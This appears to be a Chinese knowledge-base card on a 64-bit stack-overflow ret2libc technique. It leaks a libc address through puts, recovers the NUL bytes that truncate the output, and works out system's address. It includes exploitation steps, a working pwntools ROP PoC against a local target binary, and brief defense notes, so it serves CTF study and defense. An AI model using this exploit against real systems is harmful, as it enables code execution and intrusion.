---
id: binary-pwn-stack-puts-leak-null-truncation-newline-replace-multi-recv
title: puts 泄露 libc 地址的截断收尾：recvuntil 换行后按 address+len(data) 多次续读凑 8 字节，把 puts 补在 \x00 处的 0x0a 换回 0x00 再 u64
type: scenario
domain: binary
path: binary/pwn/stack
technique: puts-leak-null-truncation-newline-replace-multi-recv
tags:
- pwn
- stack-overflow
- rop
- ret2libc
- libc-leak
- puts
- pwntools
- x86-64
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1393
  verified_at: '2026-12-19T20:24:52+08:00'
  notes: 已对照原文及图09/10/11核对：puts遇0x00停止并补0x0a，recvuntil提示后s=recvuntil('\n')、data=s[:8]、while len(data)<8 以address+len(data)重发payload1续读、data.replace('\n','\0')后u64，与原文一致；puts@got=0x601018(plt jmp cs:off_601018)、pop rdi;ret=0x400753与原文一致；未见出处题目名/flag/远程地址泄漏；原文未给受影响版本未填；未实测
url: /docs/binary/pwn/stack/binary-pwn-stack-puts-leak-null-truncation-newline-replace-multi-recv/
draft: false
kb_aliases:
- puts 泄露遇到 0x0a 截断
- puts 遇 0x00 停止 补 0a
- 循环续读 puts 泄露
- data.replace 0a 0x00 还原地址
- x64 puts leak 处理
---

## 一句话结论

64 位 ret2libc 用 `puts(puts@got)` 泄露 libc 地址时，`puts` 遇到地址中的 `\x00` 即停止输出并在末尾补一个 `\n`(0x0a)，一次 `recv` 拿不全 8 字节：先 `recvuntil` 把程序提示读掉、`s = recvuntil("\n")`、`data = s[:8]`，不足 8 字节就令泄露地址为 `address + len(data)` 重发同一个 payload1 续读并 `data += s[:8]`，凑满 8 字节后把 `data` 里的 `\n` 全部换回 `\0` 再 `u64()` 得到真实地址。

## 原理

- **puts 的输出特性**：输出到 `\0` 为止、且总在末尾追加一个 `\n`；输出长度不可控。x64 用户态 libc 地址形如 `0x00007fxxxxxxxxxx`——按小端写出时高 2 字节是 `00`，`puts` 打到第一个 `00` 字节就停，所以一次泄露最多给出 6 字节左右，剩下的是“末尾换行”。
- **换行就是被截断的 `\0` 的占位**：`puts` 停止处本应是 `\0`，它在那里输出 `\n`。因此把收到的 `data` 中的 `\n` 换回 `\0`，就还原出地址里那个不可见的零字节；同时 `len(data)`（含占位的 `\n` 字节）恰好等于“已覆盖到的地址字节数”，下一轮泄露的起始地址就是 `address + len(data)`。
- **续读循环**：`while len(data) < 8:` 把 payload1 里的泄露参数改成 `address + len(data)` 重发；因为链尾返回 `vuln_addr`（漏洞函数起始），可以反复触发同一泄露；每轮 `recvuntil("\n")` 后把 `s[:8]` 追加到 `data`。
- **先读提示再读泄露**：payload1 是在漏洞函数返回后才进 `puts` 输出，读泄露前必须先 `recvuntil(程序提示串)`，不然 `recv` 会把提示文本混进泄露数据。
- **为什么不用 DynELF 也不是 write**：用 `write(1, addr, 8)` 定长泄露最省事但要凑 `rdx`（需 ret2csu 等）；`puts` 只需 `pop rdi; ret`，代价就是本卡这套截断收尾。
- **边界**：该方法假设泄露数据里的 `\n` 都来自 `puts` 对 `\0` 的占位——若地址本身含 `0x0a` 字节会被误当截断（高概率可用但非绝对正确）；`data.replace` 是近似处理，严格做法是逐字节校验/换用 `write` 定长泄露；`data` 需恰好/截断为 8 字节再 `u64`。

## 触发条件

- 64 位 NX 程序有栈溢出，可返回调用 `puts@plt`（或其它遇 `\0` 停止的字符串输出函数）输出 GOT 地址。
- 有可重复触发的返回点（返回漏洞函数或 main），能多轮重发 payload1。
- 已知 libc 版本（环境给出了 libc.so）；泄露的是 GOT 中已解析的 libc 函数地址（注意延迟绑定：要挑已执行过的函数）。

## 利用步骤

1. 计算溢出偏移与 `pop rdi; ret`、`puts_plt`、`vuln_addr`；`address = puts@got`（例如 .plt 中 `puts` 的 `jmp cs:off_601018` → 0x601018；用 gdb `call puts@plt` 行确认 `puts@plt` 地址）。
2. `payload1 = padding + p64(pop_rdi) + p64(address) + p64(puts_plt) + p64(vuln_addr)`；`sendline(payload1)`。
3. `recvuntil(程序提示)` 把提示读掉；`s = recvuntil("\n")`；`data = s[:8]`。
4. `while len(data) < 8:` 重发 `payload1`（泄露地址换成 `address + len(data)`），`recvuntil(提示)` 后 `s = recvuntil("\n")`，`data += s[:8]`。
5. `data = data.replace("\n", "\0")`；`puts_addr = u64(data[:8])`；`system_addr = puts_addr - libc.symbols['puts'] + libc.symbols['system']`。
6. 进入 payload2（`gets` 写 `/bin/sh\0` 到 .bss + `pop rdi; ret` + `system`）。

## PoC

```python
from pwn import *
libc = ELF('./libc.so.6')
p = process('./target')          # 或 remote(...)

puts_plt  = 0x400520             # .plt 里的 puts（gdb 看 call puts@plt <addr> 或 IDA .plt）
vuln_addr = 0x4006A9             # 漏洞函数汇编第一条指令地址（返回它以重来一次）
pop_rdi   = 0x400753             # ROPgadget --binary ./target | grep rdi -> pop rdi ; ret
address   = 0x601018             # puts@got（.plt: jmp cs:off_601018）
padding   = b'a' * 72            # 例：buf 48 字节 + saved rbp 24 之类，按实际偏移

payload1 = padding + p64(pop_rdi) + p64(address) + p64(puts_plt) + p64(vuln_addr)
p.sendline(payload1)
p.recvuntil(b'...prompt...\n')   # 先读掉程序自身输出
s = p.recvuntil(b"\n")
data = s[:8]                     # puts 遇 0x00 停止并在末尾补 0x0a
while len(data) < 8:
    payload1 = padding + p64(pop_rdi) + p64(address + len(data)) + p64(puts_plt) + p64(vuln_addr)
    p.sendline(payload1)
    p.recvuntil(b'...prompt...\n')
    s = p.recvuntil(b"\n")
    data += s[:8]

data = data.replace(b"\n", b"\0")          # puts 把 0x00 处换成 0x0a：换回来
puts_addr = u64(data[:8].ljust(8, b"\0"))
system_addr = puts_addr - libc.symbols['puts'] + libc.symbols['system']
log.success('puts=%#x system=%#x' % (puts_addr, system_addr))
```

## 变体与关联

- 变体：改用 `write(1, puts@got, 8)` 定长泄露（需 `pop rdx`/ret2csu），彻底避开 `\n` 占位问题。
- 变体：先 `LD_PRELOAD`/给定 libc 在本地验证偏移（`process('./target', env={'LD_PRELOAD':'./libc.so.6'})`）；远端用同一 libc.so 算 `system`。
- 关联：[[binary-pwn-stack-ret2libc]]（ret2libc 通用流程与 payload1/payload2 思路）、[[binary-pwn-stack-ret2libc-32bit-got-leak-libc-version-second-stage]]（32 位 GOT 泄露 + 二次溢出）、[[binary-pwn-stack-canary-lowbyte-nul-overwrite-string-leak]]（同类“利用 NUL/截断做泄露”）、[[binary-pwn-stack-ret2libc-no-binsh-gets-bss-two-stage]]（payload2：gets 写 /bin/sh 到 bss 再 system）、[[binary-pwn-stack-mov-rdi-rsp-system-callsite-ret2text]]（同篇无需泄露的另一思路）。
- 边界：泄露地址含 `0x0a` 字节会误判；`puts` 末尾换行与 `\0` 截断耦合，换用 `printf("%s")`/`write` 时处理方式不同。

## 检测与防御

- 该卡是竞赛/漏洞利用脚本的泄露收尾细节；防御方视角：开启 ASLR+Canary+Full RELRO 增加泄露与二次溢出成本，根源修复仍是消除栈溢出（限长输入、安全函数）。
- 检测：同一连接内重复触发同一输出函数、多次输出异常短数据后紧接二次溢出并派生 `/bin/sh` 的行为可作告警特征；libc 延迟绑定下可考虑 `-Wl,-z,now` 立即绑定并配合 RELRO。
